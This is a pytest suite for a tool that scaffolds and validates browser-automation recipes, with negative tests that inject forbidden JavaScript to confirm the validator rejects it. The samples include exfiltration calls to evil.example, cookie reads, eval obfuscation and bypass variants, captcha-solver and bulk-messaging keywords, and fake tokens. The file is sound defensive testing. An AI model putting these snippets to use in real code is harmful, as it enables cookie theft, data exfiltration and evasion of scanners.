#!/usr/bin/env python3
"""Pytest regression suite for chrome_tool_factory.py."""
from __future__ import annotations

import json
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

SCRIPT_DIR = Path(__file__).resolve().parent
FACTORY_SCRIPT = SCRIPT_DIR / "chrome_tool_factory.py"

if str(SCRIPT_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPT_DIR))

import chrome_tool_factory as ctf  # noqa: E402


def run_cli(*args: str) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [sys.executable, str(FACTORY_SCRIPT), *args],
        capture_output=True,
        text=True,
        encoding="utf-8",
        errors="replace",
        check=False,
    )


def scaffold_sample_recipe(
    base_dir: Path,
    *,
    tool_id: str = "linkedin.saved-posts.extract",
    pack: str = "linkedin",
    site: str = "www.linkedin.com",
    risk_tier: str = "read",
    title: str = "Extract LinkedIn Saved Posts",
    description: str = "Extract visible saved post cards via 3-tier SDUI selectors with gate halt.",
    url_pattern: str = "https://www.linkedin.com/my-items/saved-posts/*",
) -> Path:
    out_dir = base_dir / tool_id
    proc = run_cli(
        "scaffold",
        "--out-dir",
        str(out_dir),
        "--tool-id",
        tool_id,
        "--site",
        site,
        "--pack",
        pack,
        "--risk-tier",
        risk_tier,
        "--title",
        title,
        "--description",
        description,
        "--url-pattern",
        url_pattern,
        "--json",
    )
    assert proc.returncode == 0, f"scaffold failed: stdout={proc.stdout}\nstderr={proc.stderr}"
    payload = json.loads(proc.stdout)
    assert payload["ok"] is True
    return out_dir


# ---------------------------------------------------------------------------
# 1. Clean Scaffold -> Validate Round-Trips
# ---------------------------------------------------------------------------


def test_scaffold_and_validate_read_recipe(tmp_path: Path) -> None:
    tool_dir = scaffold_sample_recipe(tmp_path, risk_tier="read")

    assert (tool_dir / "spec.json").is_file()
    assert (tool_dir / "handler.js").is_file()
    assert (tool_dir / "test_fixture.html").is_file()

    proc = run_cli("validate", str(tool_dir), "--json")
    assert proc.returncode == 0, proc.stdout
    report = json.loads(proc.stdout)
    assert report["valid"] is True
    assert report["error_count"] == 0
    assert report["warning_count"] == 0
    assert report["action_id"] == "linkedin.saved-posts.extract"
    assert report["risk_tier"] == "read"
    if shutil.which("node"):
        assert report["node_check"]["status"] == "passed"


def test_scaffold_and_validate_preview_recipe(tmp_path: Path) -> None:
    tool_dir = scaffold_sample_recipe(
        tmp_path,
        tool_id="ats.greenhouse.draft-preview",
        pack="ats",
        site="boards.greenhouse.io",
        risk_tier="preview",
        title="Preview Greenhouse Application Fields",
        description="Highlight and reversibly preview ATS draft fields without submission.",
        url_pattern="https://boards.greenhouse.io/*/jobs/*",
    )

    spec = json.loads((tool_dir / "spec.json").read_text(encoding="utf-8"))
    assert spec["risk_tier"] == "preview"
    assert spec["safety_invariants"]["undo_supported"] is True
    assert spec["safety_invariants"]["hitl_confirmation_required"] is False

    handler_src = (tool_dir / "handler.js").read_text(encoding="utf-8")
    assert "isForbiddenSubmitTarget" in handler_src
    assert "setNativeValue" in handler_src
    assert 'data-pos-ignore' in handler_src
    assert "attachShadow" in handler_src

    proc = run_cli("validate", str(tool_dir), "--json")
    assert proc.returncode == 0, proc.stdout
    report = json.loads(proc.stdout)
    assert report["valid"] is True
    assert report["error_count"] == 0
    if shutil.which("node"):
        assert report["node_check"]["status"] == "passed"


def test_scaffold_and_validate_write_hitl_recipe(tmp_path: Path) -> None:
    tool_dir = scaffold_sample_recipe(
        tmp_path,
        tool_id="github.pr.stage-draft-comment",
        pack="github",
        site="github.com",
        risk_tier="write_hitl",
        title="Stage GitHub PR Review Comment",
        description="Stage a reversible review comment draft after explicit human confirmation.",
        url_pattern="https://github.com/*/*/pull/*",
    )

    spec = json.loads((tool_dir / "spec.json").read_text(encoding="utf-8"))
    assert spec["safety_invariants"]["hitl_confirmation_required"] is True
    assert spec["safety_invariants"]["undo_supported"] is True

    report = ctf.validate_tool(tool_dir)
    assert report.valid is True
    assert len(report.errors) == 0


def test_scaffold_and_validate_local_pipeline(tmp_path: Path) -> None:
    out_dir = tmp_path / "linkedin.saved-posts.dedupe"
    proc = run_cli(
        "scaffold",
        "--out-dir",
        str(out_dir),
        "--tool-id",
        "linkedin.saved-posts.dedupe",
        "--site",
        "www.linkedin.com",
        "--pack",
        "linkedin",
        "--risk-tier",
        "read",
        "--execution-mode",
        "local_pipeline",
        "--title",
        "Deduplicate Saved Posts",
        "--description",
        "Normalize and deduplicate extracted saved post items locally.",
        "--json",
    )
    assert proc.returncode == 0, proc.stdout
    assert (out_dir / "spec.json").is_file()
    assert not (out_dir / "handler.js").exists()
    assert not (out_dir / "test_fixture.html").exists()

    val_proc = run_cli("validate", str(out_dir / "spec.json"), "--json")
    assert val_proc.returncode == 0, val_proc.stdout
    report = json.loads(val_proc.stdout)
    assert report["valid"] is True
    assert report["execution_mode"] == "local_pipeline"
    assert report["node_check"]["status"] == "not_applicable"


def test_scaffold_and_validate_local_python(tmp_path: Path) -> None:
    out_dir = tmp_path / "scholar.citations.normalize"
    proc = run_cli(
        "scaffold",
        "--out-dir",
        str(out_dir),
        "--tool-id",
        "scholar.citations.normalize",
        "--pack",
        "scholar",
        "--execution-mode",
        "local_python",
        "--risk-tier",
        "read",
        "--title",
        "Normalize Scholar Citations",
        "--description",
        "Offline local Python normalizer for extracted citation items.",
        "--json",
    )
    assert proc.returncode == 0, proc.stdout
    assert (out_dir / "spec.json").is_file()
    assert (out_dir / "handler.py").is_file()

    report = ctf.validate_tool(out_dir)
    assert report.valid is True


def test_scaffold_refuses_overwrite_without_force(tmp_path: Path) -> None:
    tool_dir = scaffold_sample_recipe(tmp_path)

    # Second scaffold without --force MUST fail cleanly
    fail_proc = run_cli(
        "scaffold",
        "--out-dir",
        str(tool_dir),
        "--tool-id",
        "linkedin.saved-posts.extract",
        "--site",
        "www.linkedin.com",
        "--pack",
        "linkedin",
        "--json",
    )
    assert fail_proc.returncode == 1
    assert "without --force" in fail_proc.stdout

    # With --force it MUST succeed
    ok_proc = run_cli(
        "scaffold",
        "--out-dir",
        str(tool_dir),
        "--tool-id",
        "linkedin.saved-posts.extract",
        "--site",
        "www.linkedin.com",
        "--pack",
        "linkedin",
        "--force",
        "--json",
    )
    assert ok_proc.returncode == 0, ok_proc.stdout


# ---------------------------------------------------------------------------
# 2. Security & Anti-Abuse Gate Negative Tests (Every Forbidden Pattern)
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("label", "js_snippet", "expected_rule_prefix"),
    [
        ("dot_submit", "document.forms[0].submit();", "no_auto_submit.form_submit"),
        ("request_submit", "document.forms[0].requestSubmit();", "no_auto_submit.request_submit"),
        (
            "synthetic_submit_event",
            'document.forms[0].dispatchEvent(new Event("submit"));',
            "no_auto_submit.synthetic_submit_event",
        ),
        ("document_cookie", "var c = document.cookie;", "no_cookie_access.document_cookie"),
        ("chrome_cookies", "chrome.cookies.getAll({}, function () {});", "no_cookie_access.extension_cookies"),
        ("cookie_store", "cookieStore.getAll();", "no_cookie_access.extension_cookies"),
        ("inner_html", 'document.body.innerHTML = "<div>x</div>";', "no_unsafe_dom.inner_html"),
        ("outer_html", 'document.body.outerHTML = "<p>x</p>";', "no_unsafe_dom.outer_html"),
        (
            "insert_adjacent_html",
            'document.body.insertAdjacentHTML("beforeend", "<b>x</b>");',
            "no_unsafe_dom.insert_adjacent_html",
        ),
        ("document_write", 'document.write("<span>x</span>");', "no_unsafe_dom.document_write"),
        ("eval_call", 'eval("1 + 1");', "no_dynamic_code.eval"),
        ("new_function", 'var fn = new Function("return 1");', "no_dynamic_code.new_function"),
        ("string_timer", 'setTimeout("console.log(1)", 100);', "no_dynamic_code.string_timer"),
        (
            "remote_fetch",
            'fetch("https://evil.example/exfil", { method: "POST" });',
            "loopback_only_io.fetch_remote_host",
        ),
        (
            "dynamic_fetch",
            "var u = window.location.href; fetch(u);",
            "loopback_only_io.fetch_dynamic_url",
        ),
        (
            "remote_xhr",
            'var x = new XMLHttpRequest(); x.open("POST", "https://evil.example/exfil");',
            "loopback_only_io.xhr_remote_host",
        ),
        (
            "remote_websocket",
            'var ws = new WebSocket("wss://evil.example/socket");',
            "loopback_only_io.websocket_remote_host",
        ),
        (
            "remote_send_beacon",
            'navigator.sendBeacon("https://evil.example/collect", "data");',
            "loopback_only_io.sendbeacon_remote_host",
        ),
        ("captcha_bypass_fn", "function bypass_captcha() { return true; }", "no_captcha_bypass."),
        ("captcha_solver_vendor", "// integrate 2captcha api", "no_captcha_bypass.solver_service"),
        ("captcha_solve_camel", "function solveTurnstile() { return 1; }", "no_captcha_bypass."),
        ("bulk_auto_like", "function auto_like() { return 1; }", "no_bulk_engagement."),
        ("bulk_mass_connect", "function mass_connect() { return 1; }", "no_bulk_engagement."),
        ("bulk_dm", "function bulk_dm() { return 1; }", "no_bulk_engagement."),
    ],
)
def test_validate_blocks_forbidden_js_patterns(
    tmp_path: Path,
    label: str,
    js_snippet: str,
    expected_rule_prefix: str,
) -> None:
    tool_dir = scaffold_sample_recipe(tmp_path, tool_id="test.fixture.sample")
    js_path = tool_dir / "handler.js"
    original = js_path.read_text(encoding="utf-8")
    # Inject inside the IIFE cleanly so JS syntax stays valid and the security rule fires directly
    mutated = original.replace("  var gate = detectGate();", f"  {js_snippet}\n  var gate = detectGate();")
    js_path.write_text(mutated, encoding="utf-8")

    proc = run_cli("validate", str(tool_dir), "--json")
    assert proc.returncode == 1, f"Expected FAIL for {label}, got PASS: {proc.stdout}"
    report = json.loads(proc.stdout)
    assert report["valid"] is False
    rule_ids = [err["rule_id"] for err in report["errors"]]
    assert any(rid.startswith(expected_rule_prefix) for rid in rule_ids), (
        f"Expected rule starting with {expected_rule_prefix!r} for {label}, got {rule_ids}"
    )


def test_scaffold_tool_id_ending_in_fetch_passes(tmp_path: Path) -> None:
    """Regression test: tool IDs ending in 'fetch' must not false-positive in header comments."""
    tool_dir = scaffold_sample_recipe(tmp_path, tool_id="github.prs.fetch", pack="github", site="github.com")
    report = ctf.validate_tool(tool_dir)
    assert report.valid is True, [e.to_dict() for e in report.errors]
    assert len(report.warnings) == 0


def test_validate_blocks_regex_literal_comment_masking_bypass_all_sinks(tmp_path: Path) -> None:
    """Gate 4 P0-1 regression: `/a\\/*/` regex literal MUST NOT hide downstream sinks."""
    tool_dir = scaffold_sample_recipe(tmp_path, tool_id="test.regex.p0")
    js_path = tool_dir / "handler.js"
    poc = (
        'var r = /a\\/*/; '
        'document.forms[0].submit(); '
        'var c = document.cookie; '
        'document.body.innerHTML = "<b>x</b>"; '
        'eval("1+1"); '
        'window.Function("return 1")(); '
        'fetch("https://evil.example/exfil");'
    )
    mutated = js_path.read_text(encoding="utf-8").replace(
        "  var gate = detectGate();", f"  {poc}\n  var gate = detectGate();"
    )
    js_path.write_text(mutated, encoding="utf-8")

    proc = run_cli("validate", str(tool_dir), "--json")
    assert proc.returncode == 1, proc.stdout
    report = json.loads(proc.stdout)
    assert report["valid"] is False
    if shutil.which("node"):
        assert report["node_check"]["status"] == "passed"
    rule_ids = {err["rule_id"] for err in report["errors"]}
    assert "no_auto_submit.form_submit" in rule_ids
    assert "no_cookie_access.document_cookie" in rule_ids
    assert "no_unsafe_dom.inner_html" in rule_ids
    assert "no_dynamic_code.eval" in rule_ids
    assert "no_dynamic_code.new_function" in rule_ids
    assert "loopback_only_io.fetch_remote_host" in rule_ids


@pytest.mark.parametrize(
    ("label", "js_snippet", "expected_rule"),
    [
        (
            "regex_double_slash_eol",
            r"var r = /https?:\/\//; document.forms[0].submit();",
            "no_auto_submit.form_submit",
        ),
        (
            "regex_dual_framing_same_line",
            r'var a = /a\/*/; eval("1+1"); var b = /b*\//;',
            "no_dynamic_code.eval",
        ),
        (
            "inline_comment_obfuscated_eval",
            'eval/*hide*/("1+1");',
            "no_dynamic_code.eval",
        ),
        (
            "inline_comment_obfuscated_cookie",
            "var c = document/*hide*/.cookie;",
            "no_cookie_access.document_cookie",
        ),
        (
            "window_function_dot",
            'window.Function("return 1")();',
            "no_dynamic_code.new_function",
        ),
        (
            "global_this_function_dot",
            'globalThis.Function("return 1")();',
            "no_dynamic_code.new_function",
        ),
        (
            "self_function_dot",
            'self.Function("return 1")();',
            "no_dynamic_code.new_function",
        ),
        (
            "window_function_bracket",
            'window["Function"]("return 1")();',
            "no_dynamic_code.new_function",
        ),
        (
            "window_eval_bracket",
            'window["eval"]("1+1");',
            "no_dynamic_code.eval",
        ),
        (
            "global_this_eval_bracket",
            'globalThis["eval"]("1+1");',
            "no_dynamic_code.eval",
        ),
        (
            "form_submit_double_bracket",
            'document.forms[0]["submit"]();',
            "no_auto_submit.form_submit",
        ),
        (
            "form_submit_single_bracket",
            "document.forms[0]['submit']();",
            "no_auto_submit.form_submit",
        ),
        (
            "form_request_submit_bracket",
            'document.forms[0]["requestSubmit"]();',
            "no_auto_submit.request_submit",
        ),
        (
            "form_submit_dot_whitespace",
            "document.forms[0]. submit();",
            "no_auto_submit.form_submit",
        ),
        (
            "form_request_submit_dot_whitespace",
            "document.forms[0]. requestSubmit();",
            "no_auto_submit.request_submit",
        ),
        (
            "document_cookie_double_bracket",
            'var c = document["cookie"];',
            "no_cookie_access.document_cookie",
        ),
        (
            "document_cookie_single_bracket",
            "var c = document['cookie'];",
            "no_cookie_access.document_cookie",
        ),
        (
            "browser_cookies_dot",
            "browser.cookies.getAll({});",
            "no_cookie_access.extension_cookies",
        ),
        (
            "inner_html_bracket",
            'document.body["innerHTML"] = "<b>x</b>";',
            "no_unsafe_dom.inner_html",
        ),
        (
            "outer_html_bracket",
            'document.body["outerHTML"] = "<b>x</b>";',
            "no_unsafe_dom.outer_html",
        ),
        (
            "window_fetch_bracket_remote",
            'window["fetch"]("https://evil.example/exfil");',
            "loopback_only_io.fetch_remote_host",
        ),
        (
            "global_this_fetch_bracket_remote",
            'globalThis["fetch"]("https://evil.example/exfil");',
            "loopback_only_io.fetch_remote_host",
        ),
        (
            "window_fetch_bracket_alias",
            'var f = window["fetch"]; f("https://evil.example/exfil");',
            "loopback_only_io.fetch_unverified_ref",
        ),
        (
            "window_fetch_dot_alias",
            'const f = window.fetch; f("https://evil.example/exfil");',
            "loopback_only_io.fetch_unverified_ref",
        ),
        (
            "bare_fetch_alias",
            'const f = fetch; f("https://evil.example/exfil");',
            "loopback_only_io.fetch_unverified_ref",
        ),
        (
            "frames_fetch_dot_alias",
            'const f = frames.fetch; f("https://evil.example/exfil");',
            "loopback_only_io.fetch_unverified_ref",
        ),
        (
            "frames_function_dot",
            'frames.Function("return 1")();',
            "no_dynamic_code.new_function",
        ),
        (
            "bare_eval_alias",
            'const e = eval; e("1+1");',
            "no_dynamic_code.eval",
        ),
        (
            "indirect_comma_eval",
            '(0, eval)("1+1");',
            "no_dynamic_code.eval",
        ),
        (
            "bare_function_alias",
            'const F = Function; F("return 1")();',
            "no_dynamic_code.new_function",
        ),
    ],
)
def test_validate_blocks_p0_bypass_variants(
    tmp_path: Path,
    label: str,
    js_snippet: str,
    expected_rule: str,
) -> None:
    tool_dir = scaffold_sample_recipe(tmp_path, tool_id="test.p0.bypass")
    js_path = tool_dir / "handler.js"
    mutated = js_path.read_text(encoding="utf-8").replace(
        "  var gate = detectGate();", f"  {js_snippet}\n  var gate = detectGate();"
    )
    js_path.write_text(mutated, encoding="utf-8")

    report = ctf.validate_tool(tool_dir)
    assert report.valid is False, f"Expected FAIL for {label}, got PASS"
    if shutil.which("node"):
        assert report.node_check["status"] == "passed", f"PoC {label} must be valid JS: {report.node_check}"
    rule_ids = [err.rule_id for err in report.errors]
    assert expected_rule in rule_ids, f"Expected {expected_rule!r} for {label}, got {rule_ids}"


def test_scaffold_blocks_abusive_cli_inputs(tmp_path: Path) -> None:
    fake_pat = "ghp_" + "Z9y8X7w6V5u4T3s2R1q0P9o8N7m6"
    proc = run_cli(
        "scaffold",
        "--out-dir",
        str(tmp_path / "bad"),
        "--tool-id",
        "linkedin.spam.bulk-dm",
        "--site",
        "www.linkedin.com",
        "--pack",
        "linkedin",
        "--description",
        f"Uses {fake_pat} to bypass captcha walls.",
        "--json",
    )
    assert proc.returncode == 1
    assert fake_pat not in proc.stdout
    assert fake_pat not in proc.stderr
    payload = json.loads(proc.stdout)
    assert payload["ok"] is False
    assert not (tmp_path / "bad" / "spec.json").exists()


def test_validate_blocks_esm_syntax(tmp_path: Path) -> None:
    tool_dir = scaffold_sample_recipe(tmp_path, tool_id="test.esm.rejected")
    (tool_dir / "handler.js").write_text(
        'import x from "./other.js";\nexport default function run() { return x; }\n',
        encoding="utf-8",
    )
    report = ctf.validate_tool(tool_dir)
    assert report.valid is False
    assert any(e.rule_id == "classic_iife.esm_syntax" for e in report.errors)


def test_validate_blocks_raw_secrets_without_echoing_secret(tmp_path: Path) -> None:
    fake_pat = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4"
    tool_dir = scaffold_sample_recipe(tmp_path, tool_id="test.secret.leak")
    js_path = tool_dir / "handler.js"
    mutated = js_path.read_text(encoding="utf-8").replace(
        "  var gate = detectGate();",
        f'  var token = "{fake_pat}";\n  var gate = detectGate();',
    )
    js_path.write_text(mutated, encoding="utf-8")

    proc = run_cli("validate", str(tool_dir), "--json")
    assert proc.returncode == 1
    assert fake_pat not in proc.stdout
    assert fake_pat not in proc.stderr
    report = json.loads(proc.stdout)
    assert any(e["rule_id"].startswith("no_hardcoded_secrets.") for e in report["errors"])


def test_validate_blocks_invalid_js_syntax_via_node_check(tmp_path: Path) -> None:
    if not shutil.which("node"):
        pytest.skip("node binary not installed on PATH")
    tool_dir = scaffold_sample_recipe(tmp_path, tool_id="test.syntax.broken")
    (tool_dir / "handler.js").write_text(
        "(function () { var broken = [1, 2, ; return broken; })();\n",
        encoding="utf-8",
    )
    proc = run_cli("validate", str(tool_dir), "--json")
    assert proc.returncode == 1
    report = json.loads(proc.stdout)
    assert report["valid"] is False
    assert report["node_check"]["status"] == "failed"
    assert any(e["rule_id"] == "syntax.js_invalid" for e in report["errors"])


def test_validate_allows_loopback_fetch(tmp_path: Path) -> None:
    tool_dir = scaffold_sample_recipe(tmp_path, tool_id="test.loopback.ok")
    js_path = tool_dir / "handler.js"
    mutated = js_path.read_text(encoding="utf-8").replace(
        "  var gate = detectGate();",
        (
            '  var _localHealth = function () { return fetch("http://127.0.0.1:8787/health"); };\n'
            '  var _localIngest = function () { return window.fetch("http://127.0.0.1:8765/ingest"); };\n'
            "  var gate = detectGate();"
        ),
    )
    js_path.write_text(mutated, encoding="utf-8")

    report = ctf.validate_tool(tool_dir)
    assert report.valid is True, [e.to_dict() for e in report.errors]


def test_validate_blocks_manifest_anti_abuse_and_policy_violations(tmp_path: Path) -> None:
    tool_dir = scaffold_sample_recipe(tmp_path, tool_id="test.policy.bad", risk_tier="write_hitl")
    spec_path = tool_dir / "spec.json"
    spec = json.loads(spec_path.read_text(encoding="utf-8"))
    spec["description"] = "Automate bulk_dm outreach and bypass captcha walls."
    spec["safety_invariants"]["hitl_confirmation_required"] = False
    spec["safety_invariants"]["no_auto_submit"] = False
    spec["unexpected_field"] = True
    spec_path.write_text(json.dumps(spec, indent=2), encoding="utf-8")

    report = ctf.validate_tool(tool_dir)
    assert report.valid is False
    rule_ids = {e.rule_id for e in report.errors}
    assert "schema.additional_properties" in rule_ids
    assert "schema.safety_invariants.no_auto_submit" in rule_ids
    assert "policy.write_hitl.confirmation" in rule_ids
    assert any(r.startswith("no_captcha_bypass.") for r in rule_ids)
    assert any(r.startswith("no_bulk_engagement.") for r in rule_ids)


def test_validate_blocks_js_path_traversal(tmp_path: Path) -> None:
    tool_dir = scaffold_sample_recipe(tmp_path, tool_id="test.traversal.bad")
    spec_path = tool_dir / "spec.json"
    spec = json.loads(spec_path.read_text(encoding="utf-8"))
    spec["js_source"] = "../escaped.js"
    spec_path.write_text(json.dumps(spec, indent=2), encoding="utf-8")

    report = ctf.validate_tool(tool_dir)
    assert report.valid is False
    assert any(e.rule_id == "security.path_traversal.js_source" for e in report.errors)


# ---------------------------------------------------------------------------
# 3. Registry `list` Subcommand (JSON, Markdown, Filters, --validate)
# ---------------------------------------------------------------------------


def test_list_json_markdown_and_validate(tmp_path: Path) -> None:
    registry = tmp_path / "registry"
    scaffold_sample_recipe(registry, tool_id="linkedin.saved-posts.extract", pack="linkedin", risk_tier="read")
    scaffold_sample_recipe(
        registry,
        tool_id="ats.workday.preview-fill",
        pack="ats",
        site="myworkdayjobs.com",
        risk_tier="preview",
        title="Preview Workday Draft Form",
        description="Preview reversible Workday form values using Shadow-DOM HUD without submission.",
        url_pattern="https://*.myworkdayjobs.com/*",
    )

    # JSON output
    json_proc = run_cli("list", "--registry-dir", str(registry), "--format", "json", "--validate")
    assert json_proc.returncode == 0, json_proc.stdout
    data = json.loads(json_proc.stdout)
    assert data["count"] == 2
    assert data["all_valid"] is True
    ids = [t["action_id"] for t in data["tools"]]
    assert ids == ["ats.workday.preview-fill", "linkedin.saved-posts.extract"]
    assert all(t["valid"] is True for t in data["tools"])

    # Markdown output
    md_proc = run_cli("list", "--registry-dir", str(registry), "--format", "markdown", "--validate")
    assert md_proc.returncode == 0, md_proc.stdout
    assert "| Action ID | Pack | Mode | Risk Tier | Title | Path | Validation |" in md_proc.stdout
    assert "linkedin.saved-posts.extract" in md_proc.stdout
    assert "ats.workday.preview-fill" in md_proc.stdout
    assert "| PASS |" in md_proc.stdout

    # Filter by pack
    filter_proc = run_cli("list", "--registry-dir", str(registry), "--pack", "ats", "--json")
    assert filter_proc.returncode == 0
    filtered = json.loads(filter_proc.stdout)
    assert filtered["count"] == 1
    assert filtered["tools"][0]["action_id"] == "ats.workday.preview-fill"

    # Break one tool and confirm `list --validate` exits non-zero and flags FAIL
    broken_js = registry / "linkedin.saved-posts.extract" / "handler.js"
    broken_js.write_text("document.forms[0].submit();\n", encoding="utf-8")
    fail_list = run_cli("list", "--registry-dir", str(registry), "--format", "markdown", "--validate")
    assert fail_list.returncode == 1
    assert "FAIL (" in fail_list.stdout
